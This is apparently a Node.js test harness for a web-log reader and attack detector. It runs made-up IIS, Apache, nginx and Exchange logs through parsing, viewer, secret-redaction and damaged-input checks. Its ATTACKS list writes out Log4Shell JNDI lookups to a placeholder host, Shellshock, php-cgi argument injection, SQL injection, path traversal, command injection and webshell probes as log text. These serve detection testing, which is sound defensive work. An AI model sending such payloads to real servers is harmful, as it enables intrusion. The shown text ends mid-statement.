// Runs docs/evidence/weblog.js in Node on made-up web server logs and prints what it read, as JSON.
// tests/test_evidence_weblog.py reads it. Every name and address here is made up, and an attack is only its text in a log.
// Usage: node evidence_weblog.js <repo> formats   every layout, and files that are not web logs
//        node evidence_weblog.js <repo> signs     each kind of event, and ordinary traffic that must give none
//        node evidence_weblog.js <repo> look      the log viewer
//        node evidence_weblog.js <repo> damaged   cut short, scrambled and hostile files, and pieces of every size
//        node evidence_weblog.js <repo> large     60 MB logs
const path = require("path");
const [root, what] = process.argv.slice(2);
if (+process.versions.node.split(".")[0] < 20) process.exit(3);
global.window = {};
require(path.resolve(root, "docs", "evidence", "weblog.js"));
require(path.resolve(root, "docs", "evidence", "weblog.make.js"));
// As the worker gets them: from their text alone.
const R = new Function("return (" + window.TRAWL_READERS.weblog.toString() + ")()")();
const M = new Function("return (" + window.TRAWL_MAKERS.weblog.toString() + ")()")();

const S = "S3CR3T-NEVER-SHOWN", T = Date.parse("2026-03-07T03:12:00Z") / 1000, enc = new TextEncoder();
const place = (name, folder) => ({ path: "C/" + (folder || "").replace(/\\/g, "/") + "/" + name, folder: folder || "", name, size: 0, user: "", created: 0, modified: 0 });
const IIS = place("u_ex260307.log", "inetpub\\logs\\LogFiles\\W3SVC1"), APACHE = place("access.log", "Apache24\\logs");
const file = (...lines) => enc.encode(lines.join("\r\n") + "\r\n");
const OUT = "203.0.113.66", OUT2 = "198.51.100.23";

const HEAD = ["#Software: Microsoft Internet Information Services 10.0", "#Version: 1.0", "#Date: 2026-03-07 00:00:01"];
const W3C = "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken";
const row = (time, stem, status, more) => `2026-03-07 ${time} 10.0.0.5 GET ${stem} - 443 - 192.0.2.7 Mozilla/5.0+(Windows+NT+10.0) - ${status} 0 0 31${more || ""}`;
const PROXY = "DateTime,RequestId,Protocol,UrlHost,UrlStem,AuthenticationType,IsAuthenticated,AuthenticatedUser,AnchorMailbox,UserAgent,ClientIpAddress,ServerHostName,HttpStatus,BackEndStatus,Method,BackEndCookie,RequestBytes,ResponseBytes,GenericInfo,UrlQuery";
const proxy = (time, stem, who, anchor, cookie) => `2026-03-07T${time}.123Z,0a1b,Ecp,mail.example.com,${stem},FBA,${who ? "true" : "false"},${who},${anchor},"Mozilla/5.0 (Windows, test)",${OUT},EX01,200,200,POST,${cookie},900,1200,"a=1;""b""",?x=1`;

const FORMATS = {
  iis: [IIS, M.iis({ quiet: 300, requests: [{ t: "03:12:00", ip: OUT, page: "/a.aspx", query: "x=1", sent: 1234, took: 56, user: "EXAMPLE\\s.sample" }] })],
  iisChange: [IIS, M.iis({ quiet: 300, change: { t: T, fields: "date time c-ip cs-method cs-uri-stem sc-status X-Example".split(" ") }, requests: [{ t: "03:11:59", ip: OUT, page: "/before.aspx", status: 200, sent: 77 }, { t: "03:12:00", ip: OUT, page: "/after.aspx", status: 404, "X-Example": "kept" }] })],
  iisNoTop: [IIS, file("7.0+(Windows) - 200 0 0 3", row("03:12:00", "/a.aspx", 200), row("03:12:05", "/b.aspx", 404), row("03:12:09", "/c.aspx", 200))],
  iisDateAbove: [IIS, file(...HEAD, "#Fields: time c-ip cs-method cs-uri-stem sc-status", "03:12:00 192.0.2.7 GET /a.asp 200", "#Date: 2026-03-08 00:00:00", "#Fields: time c-ip cs-method cs-uri-stem sc-status", "03:12:00 192.0.2.7 GET /a.asp 404")],
  iisForwarded: [IIS, file(...HEAD, W3C + " X-Forwarded-For", row("03:12:00", "/a.aspx", 200, " 203.0.113.9,+10.0.0.4").replace("192.0.2.7", "10.0.0.4"), row("03:12:01", "/a.aspx", 200, " -").replace("192.0.2.7", "10.0.0.4"))],
  native: [place("in260307.log", "inetpub\\logs\\LogFiles\\W3SVC1"), file("192.0.2.7, -, 3/7/2026, 3:12:00, W3SVC1, WEB01, 10.0.0.5, 4502, 163, 3223, 200, 0, GET, /logo.gif, -,", "192.0.2.7, EXAMPLE\\s.sample, 03/07/26, 03:12:10, W3SVC1, WEB01, 10.0.0.5, 60, 163, 900, 404, 2, POST, /a, b.asp, x=1,")],
  ncsaIis: [place("nc260307.log", "inetpub\\logs\\LogFiles\\W3SVC1"), file("192.0.2.7 - EXAMPLE\\s.sample [07/Mar/2026:04:12:00 +0100] \"GET /a.dll?x=1 HTTP/1.0\" 200 3401")],
  httperr: [place("httperr1.log", "Windows\\System32\\LogFiles\\HTTPERR"), file("#Software: Microsoft HTTP API 2.0", "#Version: 1.0", "#Date: 2026-03-07 03:12:00", "#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri streamid sc-status s-siteid s-reason s-queuename",
    `2026-03-07 03:12:00 ${OUT} 50123 10.0.0.5 443 - - - - - - Timer_ConnectionIdle -`, `2026-03-07 03:12:04 ${OUT} 50124 10.0.0.5 443 HTTP/1.1 GET /a%20b?x=1 - 400 - URL -`)],
  combined: [APACHE, M.apache({ quiet: 300, zone: "+0100", requests: [{ t: "03:12:00", ip: OUT, page: "/a.php", query: "x=1", sent: 1234, user: "s.sample", referer: "https://www.example.com/", ua: 'A "quoted" name' }] })],
  common: [APACHE, M.apache({ quiet: 300, zone: "-0730", layout: "common", requests: [{ t: "03:12:00", ip: OUT, page: "/a.php", sent: 1234 }] })],
  vhost: [place("other_vhosts_access.log", "Apache24\\logs"), M.apache({ quiet: 300, layout: "vhost", requests: [{ t: "03:12:00", ip: OUT, page: "/a.php", sent: 1234 }] })],
  nginx: [place("access.log", "nginx\\logs"), file(`2001:db8::7 - - [07/Mar/2026:03:12:00 +0000] "GET / HTTP/2.0" 200 612 "-" "curl/8.5.0"`, `10.0.0.4 - - [07/Mar/2026:03:12:01 +0000] "GET / HTTP/1.1" 200 612 "-" "curl/8.5.0" "${OUT}"`,
    `${OUT} - - [07/Mar/2026:03:12:02 +0000] "\\x16\\x03\\x01" 400 157 "-" "-"`, `${OUT} - - [07/Mar/2026:03:12:03 +0000] "-" 408 0 "-" "-"`)],
  tomcat: [place("localhost_access_log.2026-03-07.txt", "Tomcat 10.1\\logs"), file(`192.0.2.7 - - [07/Mar/2026:03:12:00 +0000] "GET /app/index.jsp HTTP/1.1" 200 11250`, `192.0.2.7 - tomcat [07/Mar/2026:03:12:01 +0000] "GET /manager/html HTTP/1.1" 401 -`)],
  apacheError: [place("error.log", "Apache24\\logs"), file(`[Sat Mar 07 03:12:00.902022 2026] [core:error] [pid 100:tid 200] [client ${OUT}:50123] AH00126: Invalid URI in request GET /cgi-bin/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1`, `[Sat Mar 07 03:12:05 2026] [error] [client ${OUT2}] File does not exist: C:/web/old`, "    at a line below", `[Sat Mar  7 03:12:09.1 2026] [mpm_winnt:notice] [pid 100:tid 200] AH00354: Child: Starting 150 worker threads.`, `[Sat Mar 07 03:12:10 2026] [core:info] [pid 1] [client 2001:db8::7:50123] example, password=${S}`)],
  nginxError: [place("error.log", "nginx\\logs"), file(`2026/03/07 03:12:00 [error] 100#200: *5 CreateFile() "C:\\nginx/html/x" failed (2: The system cannot find the file specified), client: ${OUT}, server: www.example.com, request: "GET /x?a=1 HTTP/1.1", host: "www.example.com"`, "2026/03/07 03:12:01 [notice] 100#200: signal process started")],
  exchange: [place("HttpProxy_2026030703-1.LOG", "Program Files\\Microsoft\\Exchange Server\\V15\\Logging\\HttpProxy\\Ecp"), file(PROXY, "#Software: Microsoft Exchange Server", "#Version: 15.02.1118.007", "#Log-type: HttpProxy Logs", "#Date: 2026-03-07T03:00:00.000Z", "#Fields: " + PROXY,
    proxy("03:12:00", "/ecp/default.aspx", "EXAMPLE\\s.sample", "Sid~S-1-5-21-1-2-3-1001", ""), proxy("03:12:05", "/ecp/y.js", "", "ServerInfo~a]@ex01.example.com:444/autodiscover/x?#", `Server~${S}`))],
  ecp: [place("ECPServer20260307-1.LOG", "Program Files\\Microsoft\\Exchange Server\\V15\\Logging\\ECP\\Server"), file("#Software: Microsoft Exchange Server", "#Log-type: ECP Server Log", "#Fields: TimeStamp,ServerName,EventId,EventData", "2026-03-07T03:12:00.000Z,EX01,ECP.Request,S:TIME=15", `2026-03-07T03:12:01.000Z,EX01,ECP.Request,"S:CMD=Set-OabVirtualDirectory.ExternalUrl='http://f/<script language=""x"">'"`)],
};
const wide = (b) => new Uint8Array(Buffer.from("\ufeff" + new TextDecoder().decode(b), "utf16le"));
const OTHER = {
  empty: [IIS, new Uint8Array(0)], zeros: [IIS, new Uint8Array(5000)], binary: [IIS, Uint8Array.from({ length: 5000 }, (_, i) => (i * 7919) % 256)], words: [APACHE, file("These are only words.", "And a few more [of them] here.")],
  ftp: [place("u_ex260307.log", "inetpub\\logs\\LogFiles\\FTPSVC2"), file(...HEAD, "#Fields: date time c-ip cs-username s-ip s-port cs-method cs-uri-stem sc-status", "2026-03-07 03:12:00 192.0.2.7 - 10.0.0.5 21 USER s.sample 331")],
  ftpAnywhere: [place("log.txt"), file(...HEAD, "#Fields: date time c-ip cs-method cs-uri-stem sc-status", "2026-03-07 03:12:00 192.0.2.7 USER s.sample 331")],
  firewall: [place("pfirewall.log"), file("#Version: 1.5", "#Fields: date time action protocol src-ip dst-ip src-port dst-port", "2026-03-07 03:12:00 DROP TCP 192.0.2.7 10.0.0.5 50000 443")],
  tracking: [place("MSGTRK2026030703-1.LOG"), file("#Software: Microsoft Exchange Server", "#Log-type: Message Tracking Log", "#Fields: date-time,client-ip,client-hostname", "2026-03-07T03:12:00.000Z,10.0.0.5,EX01")],
  json: [APACHE, file('{"a": 1, "b": [1, 2, 3]}')], csv: [place("access.csv"), file("name,size", "a,1")],
};

// Each attack as text in a log, and the sign it is. One request each, answered as given.
const ATTACKS = [
  ["log4shell", { page: "/", ua: "${jndi:ldap://192.0.2.1/a}" }], ["log4shell", { page: "/a.php", query: "x=%24%7Bjndi%3Aldap%3A%2F%2F192.0.2.1%2Fa%7D" }], ["log4shell", { page: "/", referer: "${${lower:j}ndi:dns://192.0.2.1/a}" }],
  ["shellshock", { page: "/cgi-bin/a.cgi", ua: "() { :;}; echo test" }],
  ["proxyshell", { page: "/autodiscover/autodiscover.json", query: "@a.example.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@a.example.com" }], ["proxyshell", { method: "POST", page: "/autodiscover/autodiscover.json", query: `@a.example.com/powershell/?X-Rps-CAT=${S}` }],
  ["proxylogon", { method: "POST", page: "/ecp/y.js", ok: true }], ["proxylogon", { method: "POST", page: "/owa/auth/Current/themes/resources/logon.css" }],
  ["toolshell", { method: "POST", page: "/_layouts/15/ToolPane.aspx", query: "DisplayMode=Edit&a=/ToolPane.aspx", referer: "/_layouts/SignOut.aspx" }],
  ["viewstate", { page: "/a.aspx", query: "__VIEWSTATE=%2FwEyAAAA" }], ["viewstate-tool", { method: "POST", page: "/a.aspx", referer: "https://www.example.com/a.aspx", ua: "Mozilla/5.0 (Windows NT 10.0) Mozilla/5.0 (test)" }], ["edge", { page: "/moveitisapi/moveitisapi.dll", query: "action=m2" }], ["router", { page: "/shell", query: "cd+/tmp" }], ["php-cgi", { method: "POST", page: "/index.php", query: "%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input" }], ["upload", { method: "PUT", page: "/a.jsp", status: 201 }],
  ["struts", { page: "/a.action", query: "redirect:${%23a}" }], ["php-app", { method: "POST", page: "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", status: 500 }], ["edge", { page: "/tmui/login.jsp/..;/tmui/locallb/a.jsp", status: 500 }], ["router", { page: "/boaform/admin/formLogin" }],
  ["traversal", { page: "/cgi-bin/.%2e/.%2e/.%2e/a" }], ["traversal", { page: "/a.php", query: "file=../../../../etc/passwd" }], ["traversal", { page: "/a%252e%252e%252fb" }], ["traversal", { page: "/a.php", query: "page=php://filter/x" }],
  ["sql", { page: "/a.php", query: "id=1'+OR+'1'='1" }], ["sql", { page: "/a.php", query: "id=1+UNION+ALL+SELECT+NULL,NULL" }], ["sql", { page: "/a.php", query: "id=1%3BWAITFOR+DELAY+'0:0:5'" }], ["sql", { page: "/a.php", query: "id=1+and+sleep(5)" }],
  ["command", { page: "/api/run", query: "x=1%3Bcat+/tmp/a" }], ["command", { page: "/ping", query: "host=192.0.2.1%26%26whoami" }], ["script", { page: "/a.php", query: "x=%3Cscript%3Ea" }],
  ["private-files", { page: "/.env" }], ["private-files", { page: "/.git/config" }], ["private-files", { page: "/wp-config.php.bak" }],
];
// Ordinary requests that look a little like one. None may give an event.
const HARMLESS = [
  { page: "/autodiscover/autodiscover.json", query: "Email=s.sample%40example.com&Protocol=ActiveSync" }, { page: "/search.php", query: "q=credit+union+select+account" }, { page: "/search.php", query: "q=whoami" }, { page: "/people.php", query: "name=O%27Connor+and+sons" }, { page: "/.well-known/security.txt" },
  { page: "/login.aspx", query: "ReturnUrl=..%2Fhome.aspx" }, { page: "/a.php", query: "id=5&sort=dir&cmd=login" }, { page: "/a.php", query: "note=select+a+date;+then+save" }, { method: "POST", page: "/_layouts/15/ToolPane.aspx", query: "DisplayMode=Edit", user: "EXAMPLE\\s.sample", referer: "https://www.example.com/sites/a/" },
  { page: "/style..css" }, { page: "/a/../b.css" }, { page: "/environment" }, { page: "/a.php", query: "text=100%25+sure" }, { page: "/a.php", query: "price=$%7Bamount%7D" }, { page: "/a.aspx", query: "__VIEWSTATE=%2FwEPDwUK" }, { page: "/docs/the-shell.html" }, { page: "/a.php", query: "a=1&id=2&ls=3" }, { page: "/moveitisapi/moveitisapi.dll", query: "action=capa" }, { page: "/api/list", query: "public=true" }, { page: "/search", query: "jql=project%3D'A'+and+status%3D'Open'" }, { page: "/a.php", query: "note=wait;+update+me+soon" },
  { page: "/server-status", query: "auto", ip: "127.0.0.1" }, { page: "/list", query: "%24filter=Name+eq+'x'+and+Price+lt+5" }, { page: "/a.php", query: "path=../../b" }, { page: "/shell" },
];

if (what === "formats") {
  const out = { results: {}, other: {}, wide: [], secrets: [] };
  for (const [name, [where, bytes]] of Object.entries(FORMATS)) {
    const r = (out.results[name] = R.read(bytes, where));
    if (JSON.stringify(r) !== JSON.stringify(R.read(wide(bytes), where))) out.wide.push(name);
    const l = R.look(bytes, where), v = l.view({ limit: 1000 });
    if (JSON.stringify([r, v]).includes(S)) out.secrets.push(name);
    r.columns = v.columns.map((c) => c.id);
    r.rows = v.rows.filter((x) => name in { iis: 1, combined: 1, common: 1, vhost: 1 } ? x.cells[1] === OUT : true).slice(0, 5);
    r.total = v.total;
    r.filters = v.filters.map((f) => f.id);
    if (JSON.stringify(R.look(wide(bytes), where).view({ limit: 50 }).rows) !== JSON.stringify(v.rows.slice(0, 50))) out.wide.push(name + " in look");
  }
  const top = R.look(file(...HEAD, W3C), IIS).view({ q: "a" });
  out.onlyTop = [R.read(file(...HEAD, W3C), IIS).records, top.total, top.rows, top.filters];
  for (const [name, [where, bytes]] of Object.entries(OTHER)) out.other[name] = [R.read(bytes, where), R.look(bytes, where)];
  out.other.nothing = [R.read(undefined, undefined), R.read(file("a"), undefined)];
  console.log(JSON.stringify(out));
} else if (what === "signs") {
  const out = { attacks: [], harmless: [], quiet: [], cases: {}, secrets: [] };
  const both = (o) => [R.read(M.iis(o), IIS), R.read(M.apache(o), APACHE)];
  for (const [sign, a] of ATTACKS) for (const [k, r] of both({ quiet: 600, requests: [{ t: "12:12:00", ip: OUT2, ...a }] }).entries()) out.attacks.push([sign, k ? "apache" : "iis", r.events.map((e) => [e.kind, e.sign, e.level, e.host, e.count, e.t, e.first]), a.page]);
  for (const h of HARMLESS) for (const r of both({ quiet: 600, requests: [{ t: "12:12:00", ip: OUT2, ...h }] })) if (r.events.length) out.harmless.push([h, r.events]);
  for (let seed = 1; seed <= 6; seed++) for (const [k, r] of both({ seed, quiet: 4000, people: 25 * seed, inside: seed % 2 ? 10 : 0 }).entries()) out.quiet.push([seed, k, r.records, r.events.length]);

  const spray = (n, make) => Array.from({ length: n }, (_, i) => make(i)), browser = "https://www.example.com/Portal/Default.aspx";
  const CASES = {
    shell: { folder: "/Portal", requests: [{ t: "03:12:31", ip: OUT, method: "POST", page: "/Portal/Upload.aspx", referer: "https://www.example.com/Portal/Upload.aspx" }, { t: "03:12:40", ip: OUT, page: "/Portal/Uploads/photo_0412.aspx", ua: "python-requests/2.31.0" },
      { t: "03:14:02", ip: OUT, method: "POST", page: "/Portal/Uploads/photo_0412.aspx", ua: "python-requests/2.31.0", times: 14, every: 25 }] },
    shellCommand: { requests: [{ t: "11:20:30", ip: OUT, page: "/aspnet_client/system_web/4_0_30319/error.aspx", query: `cmd=whoami&pass=${S}` }] },
    shellRare: { requests: [{ t: "02:20:30", ip: OUT, method: "POST", page: "/help2.aspx", ua: "", times: 5, every: 60 }] },
    shellInside: { requests: [{ t: "02:20:30", ip: "10.0.9.9", method: "POST", page: "/images/x.aspx", times: 3 }] },
    shellSeen: { requests: [{ t: "02:20:30", ip: OUT, page: "/uploads/c99.php", status: 404 }] },
    newPage: { requests: [{ t: "09:00:00", ip: OUT, page: "/status2.aspx", status: 404, ua: "curl/8.5.0" }, { t: "15:00:00", ip: OUT, page: "/status2.aspx", ua: "curl/8.5.0" }] },
    scan: { requests: [...spray(400, (i) => ({ t: T + i, ip: OUT, page: "/old/page" + i, status: 404 })), { t: T + 500, ip: OUT, page: "/.env", status: 404 }, { t: T + 501, ip: OUT, page: "/a.php", query: "id=1'+OR+'1'='1", status: 403 }] },
    scanner: { requests: spray(5, (i) => ({ t: T + i, ip: OUT, page: "/x" + i, status: 404, ua: "Mozilla/5.00 (Nikto/2.5.0)" })) },
    refused: { requests: [{ t: "03:00:00", ip: OUT, page: "/.env", status: 404 }, { t: "03:00:09", ip: OUT, page: "/.git/config", status: 404 }, { t: "03:00:19", ip: OUT, page: "/a.php", query: "x=../../../../etc/passwd", status: 403 }] },
    guess: { requests: [{ t: "02:00:00", ip: OUT, method: "POST", page: "/wp-login.php", times: 400, every: 2 }, { t: "02:14:00", ip: OUT, method: "POST", page: "/wp-login.php", status: 302 }] },
    guessRefused: { requests: [{ t: "02:00:00", ip: OUT, method: "POST", page: "/api/login", status: 401, times: 60, every: 3 }] },
    guessOutlook: { requests: spray(40, (i) => [{ t: T + i * 9, ip: OUT, method: "POST", page: "/owa/auth.owa", status: 302 }, { t: T + i * 9 + 1, ip: OUT, page: "/owa/auth/logon.aspx", query: "replaceCurrent=1&reason=2&url=" }]).flat() },
    guessThenShell: { requests: [{ t: "02:20:30", ip: OUT, method: "POST", page: "/uploads/x.aspx", times: 3 }, { t: "02:30:00", ip: OUT, page: "/uploads/all.7z", sent: 3e7 }] },
    big: { requests: [{ t: "01:03:00", ip: OUT, page: "/Uploads/site-backup.zip", sent: 14e8 }] },
    bigMany: { requests: [{ t: "01:03:00", ip: OUT, page: "/export", query: "id=1", sent: 2e6, times: 200, every: 20 }] },
    // The same as shell, guess and big, from a visitor that says it is a search engine or a monitoring service.
    robotShell: { requests: [{ t: "03:14:02", ip: OUT, method: "POST", page: "/aspnet_client/system_web/x.aspx", ua: "Mozilla/5.0 (compatible; Googlebot/2.1)", times: 40, every: 25 }] },
    robotGuess: { requests: [{ t: "02:00:00", ip: OUT, method: "POST", page: "/wp-login.php", ua: "Mozilla/5.0+(compatible; UptimeRobot/2.0)", times: 400, every: 2 }, { t: "02:14:00", ip: OUT, method: "POST", page: "/wp-login.php", ua: "Mozilla/5.0+(compatible; UptimeRobot/2.0)", status: 302 }] },
    robotBig: { requests: [{ t: "01:03:00", ip: OUT, page: "/uploads/db.bak", ua: "Mozilla/5.0 (compatible; Googlebot/2.1)", sent: 9e8 }] },
    crawl: { requests: [{ t: "01:03:00", ip: "66.249.66.1", page: "/article", query: "id=1", ua: "Mozilla/5.0 (compatible; Googlebot/2.1)", sent: 2e6, times: 200, every: 20 }] },
    // None of these may give an event.
    office: { requests: spray(120, (i) => ({ t: T + 18000 + i * 40, ip: OUT, method: "POST", page: "/Login.aspx", status: i % 6 ? 302 : 200, referer: "https://www.example.com/Login.aspx" })) },
    hook: { requests: [{ t: "00:01:00", ip: OUT, method: "POST", page: "/webhook.php", ua: "Java/17.0.1", times: 200, every: 300 }] },
    insideApp: { requests: [{ t: "00:01:00", ip: "10.0.0.40", method: "POST", page: "/stock.ashx", ua: "Java/17.0.1", times: 200, every: 300 }] },
    probe: { requests: [{ t: "00:01:00", ip: OUT, method: "POST", page: "/health.aspx", ua: "Mozilla/5.0+(compatible; UptimeRobot/2.0)", times: 280, every: 300 }] },
    search: { requests: spray(300, (i) => ({ t: T + i * 9, ip: "192.0.2.10", page: "/gone/" + i, status: 404, ua: "Mozilla/5.0 (compatible; Googlebot/2.1)" })) },
    brokenPicture: { requests: [{ t: "00:01:00", ip: OUT, page: "/images/gone.png", status: 404, times: 3000, every: 20 }] },
    brochure: { requests: [{ t: "10:00:00", ip: OUT, page: "/downloads/brochure.zip", sent: 2e7, referer: browser }] },
    adminPage: { requests: [{ t: "10:00:00", ip: "10.0.1.20", method: "POST", page: "/admin/Edit.aspx", user: "EXAMPLE\\s.sample", referer: "https://www.example.com/admin/List.aspx", times: 6, every: 50 }] },
  };
  for (const [name, o] of Object.entries(CASES)) out.cases[name] = both({ quiet: 3000, ...o }).map((r) => ({ events: r.events, notes: r.notes }));
  // Everything comes from one address: a load balancer.
  const one = new TextDecoder().decode(M.iis({ quiet: 4000 })).replace(/ - (?:\d+\.){3}\d+ Mozilla\/5\.0/g, (_, i) => ` - 10.0.0.2 Mozilla/5.${i % 40}`);
  out.balancer = R.read(enc.encode(one), IIS);
  // Background noise: a thousand addresses that each tried one thing.
  out.noise = R.read(M.iis({ quiet: 3000, requests: spray(1000, (i) => ({ t: T + i, ip: `192.0.${i >> 8}.${i & 255}`, page: "/.env", status: 404 })) }), IIS);
  if (JSON.stringify(out).includes(S)) out.secrets.push("read");
  console.log(JSON.stringify(out));
} else if (what === "look") {
  const secrets = [{ query: `user=s.sample&password=${S}` }, { query: `ReturnUrl=%2Fa%3Ftoken%3D${S}%26b%3D1` }, { query: `code=${S}&state=${S}` }, { page: `/reset-password/${S}1234567890` }, { page: `/a;jsessionid=${S}` }, { page: `/(S(${S}abc))/a.aspx` }, { referer: `https://www.example.com/a?session_id=${S}&x=1` },
    { referer: `https://s.sample:${S}@www.example.com/a` }, { ua: `test Authorization: Basic ${S}` }, { ua: `Bearer ${S}` }, { query: `x=eyJhbGciOiJ.${S}.${S}` }, { query: `a=b%26api_key%3D${S}` }, { query: `cmd=net+user+s.sample+${S}+/add` }, { "cs(Cookie)": `ASP.NET_SessionId=${S}` }, { "cs(Authorization)": `Basic ${S}` }, { query: `sig=${S}&se=2026` }, { query: `Password%5B%5D=${S}` }];
  const fields = "date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Cookie) cs(Referer) cs(Authorization) sc-status sc-substatus sc-win32-status sc-bytes cs-bytes time-taken".split(" ");
  const plan = { quiet: 1500, fields, requests: [...secrets.map((x, i) => ({ t: T + i, ip: OUT, ...x })), { t: "05:00:00", ip: OUT2, method: "POST", page: "/uploads/x.aspx", ua: "", times: 6 }, { t: "05:10:00", ip: OUT2, page: "/caf\u00e9.html" }] };
  const bytes = new Uint8Array([...M.iis(plan), ...file(`2026-03-07 23:59:59 10.0.0.5 GET /cut.aspx password=${S}&x`)]), log = R.look(bytes, IIS), read = R.read(bytes, IIS), out = {};
  const every = [], all = log.view({ limit: 1000 });
  for (let at = 0; at < all.total; at += 1000) every.push(...log.view({ limit: 1000, offset: at }).rows);
  out.secrets = every.map((r) => JSON.stringify(r)).filter((s) => s.includes(S)).concat(JSON.stringify(read).includes(S) ? ["read"] : []);
  const apache = R.look(M.apache(plan), APACHE).view({ limit: 1000, filters: { address: [OUT] } });
  out.secrets.push(...apache.rows.map((r) => JSON.stringify(r)).filter((s) => s.includes(S)));
  out.total = all.total; out.records = read.records; out.columns = all.columns; out.filters = all.filters; out.title = all.title; out.notes = all.notes;
  out.first = all.rows[0]; out.newestFirst = every.every((r, i) => !i || !r.cells[0] || r.cells[0] <= every[i - 1].cells[0]);
  const rows = (ask) => { const v = log.view({ limit: 1000, ...ask }); return { total: v.total, cells: v.rows.slice(0, 5).map((r) => r.cells), marks: v.rows.slice(0, 5).map((r) => r.mark), more: v.rows.slice(0, 1).map((r) => r.more) }; };
  out.asks = {
    notFound: rows({ filters: { answer: ["404"] } }), posts: rows({ filters: { method: ["POST"], address: [OUT2] } }), marked: rows({ filters: { marked: ["any"] } }), shell: rows({ filters: { marked: ["web-shell"] } }), pictures: rows({ filters: { kind: ["2"] } }), odd: rows({ filters: { answer: ["odd"] } }),
    q: rows({ q: "PHOTOX" }), qPage: rows({ q: "/UPLOADS/x" }), qSpace: rows({ q: "windows nt 10.0" }), qWide: rows({ q: "caf\u00e9" }), qBoth: rows({ q: "x.aspx", filters: { answer: ["404"] } }), qPattern: rows({ q: ".*" }), nothing: rows({ filters: { answer: [] , method: null }, q: " " }),
    oldest: rows({ sort: "t", desc: false }), largest: rows({ sort: "sent" }), slowest: rows({ sort: "took" }), byAddress: rows({ sort: "host", desc: false }), byPage: rows({ sort: "page", desc: false, filters: { method: ["POST"] } }), byMethod: rows({ sort: "method", desc: false }), byAnswer: rows({ sort: "answer", desc: false }), byAgent: rows({ sort: "ua", desc: false }), unknown: rows({ sort: "nothing", filters: { other: ["x"] } }),
    late: rows({ offset: 1e9 }), strange: rows({ offset: -5, limit: -1 }) };
  // The filter's own counts must be what it gives.
  out.wrongCounts = all.filters.flatMap((f) => f.options.filter((o) => log.view({ filters: { [f.id]: [o.value] }, limit: 1 }).total !== o.n).map((o) => f.id + " " + o.value));
  console.log(JSON.stringify(out));
} else if (what === "damaged") {
  let seed = 7, runs = 0, slowest = 0;
  const random = (n) => (seed = (Math.imul(seed, 1103515245) + 12345) >>> 0, (seed >>> 8) % n), failed = [], slow = [], uneven = [];
  const timed = (name, f) => { const start = Date.now(); try { const r = f(); if (!name.startsWith("scrambled") && JSON.stringify(r || "").includes(S)) failed.push(name + ": secret"); } catch (e) { failed.push(name + ": " + e.message); } const took = Date.now() - start; runs++; slowest = Math.max(slowest, took); if (took > 4000) slow.push(name + " " + took); };
  const run = (name, bytes, where) => timed(name, () => [R.read(bytes, where), (R.look(bytes, where) || { view: () => 0 }).view({ limit: 300, q: "a", sort: "page" })]);
  const pieces = (bytes, where, next) => { const log = R.open(where); for (let i = 0; i < bytes.length;) { const n = next(); log.push(bytes.subarray(i, i + n)); i += n; } return JSON.stringify(log.end()); };
  for (const [name, [where, bytes]] of Object.entries({ ...FORMATS, ...OTHER })) {
    for (let i = 0; i < 25; i++) run(name, bytes.subarray(0, random(bytes.length + 1)), where);
    for (let i = 0; i < 25; i++) { const b = bytes.slice(); for (let k = 0; k < 30; k++) b[random(b.length)] = random(256); run("scrambled " + name, b, where); } // the word "password" can be scrambled too, so what follows it can show
    for (const b of [bytes, wide(bytes)]) { const one = JSON.stringify(R.read(b, where)); for (const [k, next] of [["1", () => 1], ["7", () => 7], ["odd", () => 1 + random(300)], ["large", () => 5000 + random(90000)]]) if (pieces(b, where, next) !== one) uneven.push(name + " " + k); }
  }
  // A log of several blocks with letters outside ASCII, lines far too long, rubbish and a broken end, in odd pieces.
  const parts = [M.iis({ quiet: 9000, people: 90, requests: [{ t: "05:00:00", ip: OUT, method: "POST", page: "/uploads/caf\u00e9.aspx", times: 30 }] }), Uint8Array.from({ length: 4000 }, () => random(256)), file("", "x".repeat(700000), row("23:00:00", "/a.aspx", 200)), new Uint8Array(60000), file("", "y".repeat(30000)), M.iis({ quiet: 9000, seed: 2 }), enc.encode("2026-03-07 23:59:59 10.0.0.5 GET /cut")];
  const long = new Uint8Array(parts.reduce((n, p) => n + p.length, 0));
  parts.reduce((at, p) => (long.set(p, at), at + p.length), 0);
  const whole = R.read(long, IIS), one = JSON.stringify(whole);
  for (const [k, next] of [["1000", () => 1000], ["65536", () => 65536], ["1 MB and one", () => 1048577], ["mixed", () => 1 + random(random(2) ? 50 : 400000)]]) if (pieces(long, IIS, next) !== one) uneven.push("long " + k);
  const seen = R.look(long, IIS), sum = seen.view({ limit: 1 });
  // Lines made to be slow: a piece of the real thing over and over, or one very long line.
  const top = [...HEAD, W3C].join("\n") + "\n", MB = 2 * 1024 ** 2, fill = (s) => enc.encode(top + s.repeat(Math.ceil(MB / s.length)));
  const stem = (page, query) => `2026-03-07 03:12:00 10.0.0.5 GET ${page} ${query} 443 - ${OUT} a - 200 0 0 1\n`;
  const HOSTILE = [" ", "\n", "\r", "%", "%25", "'", stem("/", "x=" + "%0A".repeat(5000)), stem("/", "x=" + "'+".repeat(8000)), stem("/", "x='" + "+".repeat(18000)), stem("/a" + "/..".repeat(5000), "-"), stem("/", "x=" + "union+".repeat(2500)), stem("/", "x=" + "union/**/".repeat(2000)), stem("/", "&".repeat(18000)), stem("/", "a=".repeat(9000)),
    stem("/", "${".repeat(9000)), stem("/" + "reset".repeat(3000) + "/", "-"), stem("/" + "(S(".repeat(5000), "-"), stem("/", "wget+" + "-a+".repeat(5000)), stem("/", "<img+".repeat(3500)), stem("/", "autodiscover.json".repeat(1000)), stem("/autodiscover.json".repeat(1000), "-"), stem("/", "eyJ".repeat(6000)), stem("/", "://".repeat(6000)), stem("/", "%2525252525".repeat(1500)), stem("/", '"'.repeat(18000))];
  for (const s of HOSTILE) run("hostile " + JSON.stringify(s.slice(0, 70)), fill(s), IIS);
  const lead = `${OUT} - - [07/Mar/2026:03:12:00 +0000] `;
